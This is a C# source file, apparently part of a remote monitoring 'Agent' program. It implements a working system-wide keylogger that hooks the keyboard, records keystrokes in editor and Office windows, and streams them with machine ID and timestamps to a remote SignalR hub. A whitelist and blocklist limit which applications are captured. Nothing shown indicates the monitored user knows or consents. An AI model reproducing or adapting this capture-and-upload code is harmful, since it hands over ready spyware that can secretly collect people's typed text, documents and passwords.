#nullable enable
using System;
using System.Collections.Concurrent;
using System.Collections.Generic;
using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Text;
using System.Text.Json;
using System.Threading;
using System.Threading.Tasks;
using System.Windows.Forms;
using Microsoft.AspNetCore.SignalR.Client;

namespace Agent.Services;

/// <summary>
/// Low-level keyboard hook service. Uses WH_KEYBOARD_LL to capture all keystrokes
/// system-wide and buffers them by active window, flushing on Enter, window change, or timeout.
/// </summary>
public sealed class KeyloggerService : IDisposable
{
    // ──────────────────────────── Win32 Imports ────────────────────────────
    private delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);

    [DllImport("user32.dll", SetLastError = true)]
    private static extern IntPtr SetWindowsHookEx(int idHook, LowLevelKeyboardProc lpfn, IntPtr hMod, uint dwThreadId);

    [DllImport("user32.dll", SetLastError = true)]
    [return: MarshalAs(UnmanagedType.Bool)]
    private static extern bool UnhookWindowsHookEx(IntPtr hhk);

    [DllImport("user32.dll", SetLastError = true)]
    private static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);

    [DllImport("user32.dll")]
    private static extern IntPtr GetForegroundWindow();

    [DllImport("user32.dll", CharSet = CharSet.Unicode)]
    private static extern int GetWindowText(IntPtr hWnd, StringBuilder text, int count);

    [DllImport("user32.dll")]
    private static extern uint GetWindowThreadProcessId(IntPtr hWnd, out uint processId);

    [DllImport("user32.dll")]
    private static extern short GetKeyState(int nVirtKey);

    [DllImport("user32.dll")]
    [return: MarshalAs(UnmanagedType.Bool)]
    private static extern bool PostThreadMessage(int idThread, uint msg, IntPtr wParam, IntPtr lParam);

    [DllImport("kernel32.dll", CharSet = CharSet.Unicode)]
    private static extern IntPtr GetModuleHandle(string? lpModuleName);

    // ──────────────────────────── Constants ────────────────────────────────
    private const int WH_KEYBOARD_LL = 13;
    private const int WM_KEYDOWN     = 0x0100;
    private const int WM_SYSKEYDOWN  = 0x0104;
    private const uint WM_QUIT       = 0x0012;
    private const int VK_CAPITAL     = 0x14;
    private const int VK_SHIFT       = 0x10;
    private const int VK_RETURN      = 0x0D;

    /// <summary>
    /// Privacy sandbox: chỉ bắt phím khi process đang focus thuộc whitelist
    /// (editor / office). Ứng dụng riêng tư (browser, chat, …) bị bỏ qua.
    /// So khớp không phân biệt hoa thường với ProcessName.
    /// </summary>
    private static readonly HashSet<string> AllowedProcessNames = new(StringComparer.OrdinalIgnoreCase)
    {
        // Text editors
        "notepad", "notepad++", "wordpad", "write",
        "code", "code - insiders", "devenv", "cursor",
        "sublime_text", "atom", "brackets", "notepad2", "notepad3",
        // Microsoft Office
        "winword", "excel", "powerpnt", "onenote", "onenoteim",
        // LibreOffice / OpenOffice
        "soffice", "swriter", "scalc", "simpress",
        // Other document apps
        "wpwin", "acrobat", "acrord32",
    };

    /// <summary>
    /// Blacklist cứng — luôn bỏ qua dù có trùng whitelist (phòng trường hợp đặt tên lạ).
    /// </summary>
    private static readonly HashSet<string> BlockedProcessNames = new(StringComparer.OrdinalIgnoreCase)
    {
        "chrome", "msedge", "msedgewebview2", "firefox", "opera", "brave",
        "iexplore", "vivaldi", "chromium",
        "discord", "telegram", "telegramdesktop", "zalo", "zalopc",
        "skype", "skypeapp", "slack", "teams", "ms-teams",
        "whatsapp", "signal", "viber", "line",
        "outlook", "olk", "mail", "thunderbird",
        "spotify", "steam", "epicgameslauncher",
    };

    // ──────────────────────────── Fields ───────────────────────────────────
    private readonly HubConnection _connection;
    private readonly string _machineId;
    private readonly LowLevelKeyboardProc _proc; // keep ref so GC doesn't collect

    private IntPtr _hookId   = IntPtr.Zero;
    private Thread? _hookThread;
    private int     _hookThreadId;

    private readonly object _bufferLock      = new();
    private List<string>    _buffer          = new();
    private string          _currentWindow   = string.Empty;
    private DateTime        _bufferStartTime = DateTime.UtcNow;

    private System.Threading.Timer?   _flushTimer;
    private volatile bool _running;

    // Async send queue so we never block the hook callback
    private readonly ConcurrentQueue<(string window, List<string> keys, DateTime start, DateTime end)> _sendQueue = new();
    private Task? _senderTask;
    private CancellationTokenSource? _senderCts;

    // ──────────────────────────── Constructor ──────────────────────────────
    public KeyloggerService(string machineId, HubConnection connection)
    {
        _machineId  = machineId;
        _connection = connection;
        _proc       = HookCallback; // must store so delegate isn't collected
    }

    // ──────────────────────────── Public API ───────────────────────────────
    public void Start()
    {
        if (_running) return;
        _running = true;

        _senderCts  = new CancellationTokenSource();
        _senderTask = Task.Run(() => DrainSendQueueAsync(_senderCts.Token));

        // The hook MUST be installed on a thread that pumps Win32 messages.
        // We create a dedicated STA thread running Application.Run() for this.
        _hookThread = new Thread(HookThreadProc) { IsBackground = true, Name = "KeyHookThread" };
        _hookThread.SetApartmentState(ApartmentState.STA);
        _hookThread.Start();

        // Periodic flush interval.
        _flushTimer = new System.Threading.Timer(_ => FlushBuffer(), null,
            TimeSpan.FromSeconds(9), TimeSpan.FromSeconds(9));

        Console.WriteLine("[Keylogger] Started.");
    }

    public void Stop()
    {
        if (!_running) return;
        _running = false;

        _flushTimer?.Dispose();
        _flushTimer = null;

        // Ask the hook thread to exit its message loop
        if (_hookThreadId != 0)
            PostThreadMessage(_hookThreadId, WM_QUIT, IntPtr.Zero, IntPtr.Zero);

        // Flush any remaining buffer
        FlushBuffer();

        _senderCts?.Cancel();

        Console.WriteLine("[Keylogger] Stopped.");
    }

    public void Dispose()
    {
        Stop();
        _senderCts?.Dispose();
    }

    // ──────────────────────────── Hook Thread ──────────────────────────────
    private void HookThreadProc()
    {
        _hookThreadId = AppDomain.CurrentDomain
            .GetData("HookThreadId_fetch") is int ? 0 : 0; // placeholder
        // Proper thread-id retrieval via kernel32
        _hookThreadId = GetCurrentThreadId();

        using var curProcess = System.Diagnostics.Process.GetCurrentProcess();
        using var curModule  = curProcess.MainModule!;
        _hookId = SetWindowsHookEx(WH_KEYBOARD_LL, _proc,
            GetModuleHandle(curModule.ModuleName), 0);

        if (_hookId == IntPtr.Zero)
        {
            Console.WriteLine($"[Keylogger] Failed to install hook (error {Marshal.GetLastWin32Error()}).");
            return;
        }

        // Pump messages — this is what makes the hook fire
        Application.Run();

        // Cleanup after message loop exits
        if (_hookId != IntPtr.Zero)
        {
            UnhookWindowsHookEx(_hookId);
            _hookId = IntPtr.Zero;
        }
    }

    [DllImport("kernel32.dll")]
    private static extern int GetCurrentThreadId();

    // ──────────────────────────── Privacy filter ───────────────────────────
    private static bool IsCaptureAllowed(string processName)
    {
        if (string.IsNullOrWhiteSpace(processName) || processName == "Unknown")
            return false;

        if (BlockedProcessNames.Contains(processName))
            return false;

        return AllowedProcessNames.Contains(processName);
    }

    // ──────────────────────────── Hook Callback ────────────────────────────
    private IntPtr HookCallback(int nCode, IntPtr wParam, IntPtr lParam)
    {
        if (nCode >= 0 && (wParam == (IntPtr)WM_KEYDOWN || wParam == (IntPtr)WM_SYSKEYDOWN))
        {
            var vkCode = Marshal.ReadInt32(lParam);
            var keyStr = TranslateKey(vkCode);
            var appName = GetActiveAppName();
            var allowed = IsCaptureAllowed(appName);

            lock (_bufferLock)
            {
                // Window changed → flush old buffer (chỉ nếu đang ghi app được phép)
                if (!string.Equals(appName, _currentWindow, StringComparison.Ordinal)
                    && _buffer.Count > 0)
                {
                    EnqueueFlush();
                }

                _currentWindow = appName;

                // Sandbox: bỏ qua phím trên app không thuộc whitelist
                if (!allowed || keyStr is null)
                    return CallNextHookEx(_hookId, nCode, wParam, lParam);

                _buffer.Add(keyStr);

                // Flush immediately on Enter
                if (vkCode == VK_RETURN && _buffer.Count > 0)
                    EnqueueFlush();
            }
        }

        return CallNextHookEx(_hookId, nCode, wParam, lParam);
    }

    // ──────────────────────────── Buffer Helpers ───────────────────────────
    // Called while holding _bufferLock
    private void EnqueueFlush()
    {
        if (_buffer.Count == 0) return;
        _sendQueue.Enqueue((_currentWindow, _buffer, _bufferStartTime, DateTime.UtcNow));
        _buffer          = new List<string>();
        _bufferStartTime = DateTime.UtcNow;
    }

    // Called from timer (no lock needed — acquires one internally)
    private void FlushBuffer()
    {
        lock (_bufferLock)
        {
            EnqueueFlush();
        }
    }

    // ──────────────────────────── Send Queue ───────────────────────────────
    private async Task DrainSendQueueAsync(CancellationToken ct)
    {
        while (!ct.IsCancellationRequested)
        {
            while (_sendQueue.TryDequeue(out var item))
            {
                await TrySendAsync(item.window, item.keys, item.start, item.end);
            }

            try { await Task.Delay(200, ct); }
            catch (TaskCanceledException) { break; }
        }

        // Drain remaining on shutdown
        while (_sendQueue.TryDequeue(out var item))
            await TrySendAsync(item.window, item.keys, item.start, item.end);
    }

    private async Task TrySendAsync(string window, List<string> keys, DateTime start, DateTime end)
    {
        if (keys.Count == 0) return;
        if (_connection.State != HubConnectionState.Connected) return;

        try
        {
            var payload = new
            {
                machineId    = _machineId,
                window       = window,
                content      = string.Concat(keys),
                timestamp    = start.ToUniversalTime().ToString("O"),
                endTimestamp = end.ToUniversalTime().ToString("O"),
            };

            await _connection.InvokeAsync("PublishKeyLog", _machineId,
                JsonSerializer.Serialize(payload));
        }
        catch (Exception ex)
        {
            Console.WriteLine($"[Keylogger] Send error: {ex.Message}");
        }
    }

    // ──────────────────────────── Window Title ─────────────────────────────
    private static string GetActiveWindowTitle()
    {
        var hwnd = GetForegroundWindow();
        var sb   = new StringBuilder(512);
        GetWindowText(hwnd, sb, sb.Capacity);
        return sb.ToString();
    }

    private static string GetActiveAppName()
    {
        var hwnd = GetForegroundWindow();
        if (hwnd == IntPtr.Zero)
        {
            return "Unknown";
        }

        try
        {
            GetWindowThreadProcessId(hwnd, out var pid);
            if (pid != 0)
            {
                using var process = Process.GetProcessById((int)pid);
                if (!string.IsNullOrWhiteSpace(process.ProcessName))
                {
                    return process.ProcessName;
                }
            }
        }
        catch
        {
            // Fall back to parsing the window title.
        }

        var title = GetActiveWindowTitle();
        if (string.IsNullOrWhiteSpace(title))
        {
            return "Unknown";
        }

        var lastDash = title.LastIndexOf(" - ", StringComparison.Ordinal);
        if (lastDash >= 0 && lastDash + 3 < title.Length)
        {
            var suffix = title[(lastDash + 3)..].Trim();
            if (!string.IsNullOrWhiteSpace(suffix))
            {
                return suffix;
            }
        }

        return title.Trim();
    }

    // ──────────────────────────── Key Translation ──────────────────────────
    /// <returns>String representation of the key, or null to ignore.</returns>
    private static string? TranslateKey(int vk)
    {
        return vk switch
        {
            0x08 => "[Backspace]",
            0x09 => "[Tab]",
            0x0D => "[Enter]",
            0x10 => "[Shift]",
            0x11 => "[Ctrl]",
            0x12 => "[Alt]",
            0xA0 => "[Shift]", // VK_LSHIFT
            0xA1 => "[Shift]", // VK_RSHIFT
            0xA2 => "[Ctrl]",  // VK_LCONTROL
            0xA3 => "[Ctrl]",  // VK_RCONTROL
            0xA4 => "[Alt]",   // VK_LMENU
            0xA5 => "[Alt]",   // VK_RMENU
            0x13 => "[Pause]",
            0x14 => "[CapsLock]",
            0x1B => "[Esc]",
            0x20 => " ",
            0x21 => "[PageUp]",
            0x22 => "[PageDown]",
            0x23 => "[End]",
            0x24 => "[Home]",
            0x25 => "[←]",
            0x26 => "[↑]",
            0x27 => "[→]",
            0x28 => "[↓]",
            0x2C => "[PrintScreen]",
            0x2D => "[Insert]",
            0x2E => "[Delete]",
            0x5B => "[Win]",
            0x5D => "[Menu]",
            0x70 => "[F1]", 0x71 => "[F2]",  0x72 => "[F3]",  0x73 => "[F4]",
            0x74 => "[F5]", 0x75 => "[F6]",  0x76 => "[F7]",  0x77 => "[F8]",
            0x78 => "[F9]", 0x79 => "[F10]", 0x7A => "[F11]", 0x7B => "[F12]",
            0x90 => "[NumLock]",
            0x91 => "[ScrollLock]",
            _    => GetPrintableChar(vk),
        };
    }

    private static string? GetPrintableChar(int vk)
    {
        bool capsLock  = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
        bool shiftDown = (GetKeyState(VK_SHIFT)   & 0x8000) != 0;
        bool upper     = capsLock ^ shiftDown;

        // Alphabet A–Z
        if (vk is >= 0x41 and <= 0x5A)
            return upper ? ((char)vk).ToString() : ((char)(vk + 32)).ToString();

        // Number row 0–9
        if (vk is >= 0x30 and <= 0x39)
        {
            if (!shiftDown) return ((char)vk).ToString();
            string[] sym = { ")", "!", "@", "#", "$", "%", "^", "&", "*", "(" };
            return sym[vk - 0x30];
        }

        // Numpad 0–9
        if (vk is >= 0x60 and <= 0x69)
            return ((char)('0' + vk - 0x60)).ToString();

        // Numpad operators
        return vk switch
        {
            0x6A => "*",
            0x6B => "+",
            0x6D => "-",
            0x6E => ".",
            0x6F => "/",
            0xBA => shiftDown ? ":" : ";",
            0xBB => shiftDown ? "+" : "=",
            0xBC => shiftDown ? "<" : ",",
            0xBD => shiftDown ? "_" : "-",
            0xBE => shiftDown ? ">" : ".",
            0xBF => shiftDown ? "?" : "/",
            0xC0 => shiftDown ? "~" : "`",
            0xDB => shiftDown ? "{" : "[",
            0xDC => shiftDown ? "|" : "\\",
            0xDD => shiftDown ? "}" : "]",
            0xDE => shiftDown ? "\"" : "'",
            _    => $"[{vk:X2}]",
        };
    }
}
